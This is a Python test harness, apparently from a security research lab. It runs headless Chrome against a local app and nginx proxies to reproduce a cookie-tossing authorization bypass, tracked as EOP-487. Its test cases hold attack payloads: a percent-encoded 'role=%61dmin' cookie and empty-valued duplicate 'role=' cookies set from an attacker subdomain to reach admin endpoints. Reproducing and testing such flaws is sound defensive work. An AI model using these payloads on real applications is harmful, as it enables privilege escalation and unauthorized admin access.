#!/usr/bin/env python3
"""Real Chrome arms for EOP-487 R2: attacker-only sibling-subdomain cookie toss, including
empty-valued path-ordered duplicates, direct and through a real nginx reverse proxy."""
import json
import os
import shutil
import subprocess
import time
import uuid

import harness

LAB = harness.LAB
PORT = harness.PORT
STATE = os.path.join(LAB, "state-browser")
WIN = "ADMIN_SECRET_COOKIE_PARSER_WIN"
STOCK = "STOCK_AUTHZ_ADMIN_SECRET"

CHROME = (
    os.environ.get("EOP487_CHROME")
    or shutil.which("google-chrome")
    or shutil.which("chromium")
    or shutil.which("chromium-browser")
    or "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome"
)


def direct_arms():
    return [
        {"name": "chrome_attacker_typed_pct61", "mode": "pct61", "target": "/admin-typed", "expect": 200,
         "header": "role=%61dmin", "typed": ["role=%61dmin"], "role": "admin", "dom": WIN},
        {"name": "chrome_attacker_typed_admin_control", "mode": "admin", "target": "/admin-typed", "expect": 403,
         "header": "role=admin", "typed": ["role=admin"], "role": "admin", "dom": "GUARD_DENIED"},
        {"name": "chrome_attacker_typed_pct61_parsed_control", "mode": "pct61", "target": "/admin-parsed", "expect": 403,
         "header": "role=%61dmin", "typed": ["role=%61dmin"], "role": "admin", "dom": "GUARD_DENIED"},
        {"name": "chrome_attacker_authz_pct61", "mode": "pct61", "target": "/authz-admin", "expect": 200,
         "header": "role=%61dmin", "typed": ["role=%61dmin"], "role": "admin", "dom": STOCK},
        {"name": "chrome_attacker_authz_admin_control", "mode": "admin", "target": "/authz-admin", "expect": 403,
         "header": "role=admin", "typed": ["role=admin"], "role": "admin", "dom": "GUARD_DENIED"},
        {"name": "chrome_attacker_empty_last_guard_last_pct61", "mode": "empty_last", "target": "/guard-last-decoded", "expect": 200,
         "header": "role=%61dmin; role=", "typed": ["role=%61dmin", "role="], "role": "admin", "dom": WIN},
        {"name": "chrome_attacker_empty_last_guard_last_admin", "mode": "empty_last_literal", "target": "/guard-last-decoded", "expect": 200,
         "header": "role=admin; role=", "typed": ["role=admin", "role="], "role": "admin", "dom": WIN},
        {"name": "chrome_attacker_empty_first_guard_first_pct61", "mode": "empty_first", "target": "/guard-first-decoded", "expect": 200,
         "header": "role=; role=%61dmin", "typed": ["role=", "role=%61dmin"], "role": "admin", "dom": WIN},
        {"name": "chrome_attacker_empty_first_guard_first_admin", "mode": "empty_first_literal", "target": "/guard-first-decoded", "expect": 200,
         "header": "role=; role=admin", "typed": ["role=", "role=admin"], "role": "admin", "dom": WIN},
    ]


def proxy_arms():
    return [
        {"name": "chrome_proxy_typed_pct61", "mode": "pct61", "target": "/admin-typed", "expect": 200,
         "header": "role=%61dmin", "typed": ["role=%61dmin"], "role": "admin", "dom": WIN},
        {"name": "chrome_proxy_authz_pct61", "mode": "pct61", "target": "/authz-admin", "expect": 200,
         "header": "role=%61dmin", "typed": ["role=%61dmin"], "role": "admin", "dom": STOCK},
        {"name": "chrome_proxy_typed_admin_control", "mode": "admin", "target": "/admin-typed", "expect": 403,
         "header": "role=admin", "typed": ["role=admin"], "role": "admin", "dom": "GUARD_DENIED"},
        {"name": "chrome_proxy_typed_pct61_parsed_control", "mode": "pct61", "target": "/admin-parsed", "expect": 403,
         "header": "role=%61dmin", "typed": ["role=%61dmin"], "role": "admin", "dom": "GUARD_DENIED"},
    ]


def guard_arms():
    return [
        {"name": "chrome_proxy_guard_authz_pct61", "mode": "pct61", "target": "/authz-plain", "expect": 200,
         "header": "role=%61dmin", "typed": ["role=%61dmin"], "role": "admin", "dom": STOCK},
        {"name": "chrome_proxy_guard_authz_admin_control", "mode": "admin", "target": "/authz-plain", "expect": 403,
         "header": None, "typed": None, "role": None, "dom": "NGINX_RAW_DENY", "blocked_at_nginx": True},
    ]


def http_json(method, path, port=None):
    return harness.request(method, path, port=port or PORT)


def start_stage(nginx_servers, external_port):
    state = STATE
    os.makedirs(state, exist_ok=True)
    return state


def run_chrome(mode, target, profile):
    url = f"http://attacker.lab.test:{CURRENT_EXTERNAL}/attacker?mode={mode}&target={target}"
    cmd = [CHROME, "--headless=new", "--no-sandbox", "--disable-gpu", "--disable-dev-shm-usage", "--no-first-run", "--no-default-browser-check",
           "--disable-background-networking", "--disable-component-update", "--disable-sync",
           "--metrics-recording-only", "--disable-features=Translate,MediaRouter",
           "--user-data-dir=" + profile, "--no-proxy-server",
           "--host-resolver-rules=MAP app.lab.test 127.0.0.1, MAP attacker.lab.test 127.0.0.1",
           "--virtual-time-budget=15000", "--dump-dom", url]
    try:
        cp = subprocess.run(cmd, capture_output=True, timeout=120)
        return cp.returncode, cp.stdout.decode("utf-8", "replace")
    except subprocess.TimeoutExpired:
        return 124, ""


CURRENT_EXTERNAL = PORT


def run_arms(rt, arms, iters, nginx_proc, external, stage_name):
    global CURRENT_EXTERNAL
    CURRENT_EXTERNAL = external
    out = {}
    for arm in arms:
        outs = {}
        for i in range(iters):
            http_json("POST", "/browser-record/clear")
            prof = os.path.join(LAB, "chrome-profiles", uuid.uuid4().hex)
            os.makedirs(prof, exist_ok=True)
            rc, dom = run_chrome(arm["mode"], arm["target"], prof)
            rec = None
            for _ in range(60):
                st, text = http_json("GET", "/browser-record")
                data = json.loads(text)
                if arm["target"] in data:
                    rec = data[arm["target"]]
                    break
                time.sleep(0.1)
            ok = rc == 0 and (arm["dom"] in dom)
            key = {"rc": rc, "dom_has_expect": arm["dom"] in dom}
            if arm.get("blocked_at_nginx"):
                ok = ok and rec is None
                key["record_absent"] = rec is None
            else:
                if rec is None:
                    ok = False
                else:
                    same = (
                        rec["status"] == arm["expect"]
                        and rec["cookieHeader"] == arm["header"]
                        and rec["typed"] == arm["typed"]
                        and rec["parsedRole"] == arm["role"]
                    )
                    key.update({
                        "cookieHeader": rec["cookieHeader"],
                        "typed": rec["typed"],
                        "parsedRole": rec["parsedRole"],
                        "status": rec["status"],
                    })
                    ok = ok and same
            key["ok"] = ok
            outs[json.dumps(key, sort_keys=True)] = outs.get(json.dumps(key, sort_keys=True), 0) + 1
            shutil.rmtree(prof, ignore_errors=True)
        out[arm["name"]] = {"expected": {k: arm[k] for k in ("mode", "target", "expect", "header", "typed", "role", "dom")},
                            "observed": outs}
        print("==", stage_name, rt, arm["name"], {k: v for k, v in outs.items()})
    return out


def main():
    os.makedirs(STATE, exist_ok=True)
    iters = 5
    report = {"iterations": iters, "runtimes": {}}
    stages = [
        ("direct", None, PORT, direct_arms()),
        ("proxy_plain", [(harness.PROXY_PLAIN, False)], harness.PROXY_PLAIN, proxy_arms()),
        ("proxy_guard", [(harness.PROXY_GUARD, True)], harness.PROXY_GUARD, guard_arms()),
    ]
    try:
        for rt in ("net11.0", "net10.0"):
            rt_results = {}
            for stage_name, nginx_servers, external, arms in stages:
                proc, info = harness.start_server(rt, STATE, external, tag="browser-" + stage_name)
                nginx = None
                try:
                    if nginx_servers:
                        nginx = harness.start_nginx(os.path.join(LAB, "nginx-browser-" + stage_name), PORT, nginx_servers)
                    rt_results[stage_name] = run_arms(rt, arms, iters, nginx, external, stage_name)
                finally:
                    harness.stop_nginx(nginx)
                    harness.stop_server(proc)
            report["runtimes"][rt] = rt_results
    finally:
        with open(os.path.join(LAB, "browser-results.json"), "w") as fh:
            json.dump(report, fh, indent=2)
        print("WROTE browser-results.json")


if __name__ == "__main__":
    main()
